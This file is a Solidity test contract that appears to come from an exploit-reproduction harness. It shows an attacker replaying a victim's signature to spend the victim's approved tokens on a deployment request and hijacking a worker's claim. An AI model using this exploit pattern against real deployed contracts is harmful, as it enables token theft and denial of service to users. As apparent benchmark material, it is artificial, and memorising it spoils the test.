// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_213_L01_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    bytes32 private constant PROJECT_A = keccak256("projectA");
    bytes32 private constant PROJECT_B = keccak256("projectB");
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER = "app.crestal.network";

    address private victim;
    address private attacker = address(0xB0B);
    address private legitWorker = address(0xC0FFEE);

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        _fundVictim();

        bytes32 reqA = _createSignedRequestA();
        bytes32 reqB = _createRequestB();

        vm.prank(legitWorker);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, PROJECT_B, reqB)
        );
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(PROJECT_A, reqA);

        vm.prank(legitWorker);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, PROJECT_A, reqA)
        );
        assertFalse(okAfter, "after probe succeeded");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createSignedRequestA() private returns (bytes32) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_A, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        return blueprint.createAgentWithTokenWithSig(
            PROJECT_A,
            PROPOSAL,
            address(0),
            SERVER,
            address(mockToken),
            sig
        );
    }

    function _createRequestB() private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createProjectIDAndDeploymentRequest(PROJECT_B, PROPOSAL, SERVER);
    }
}
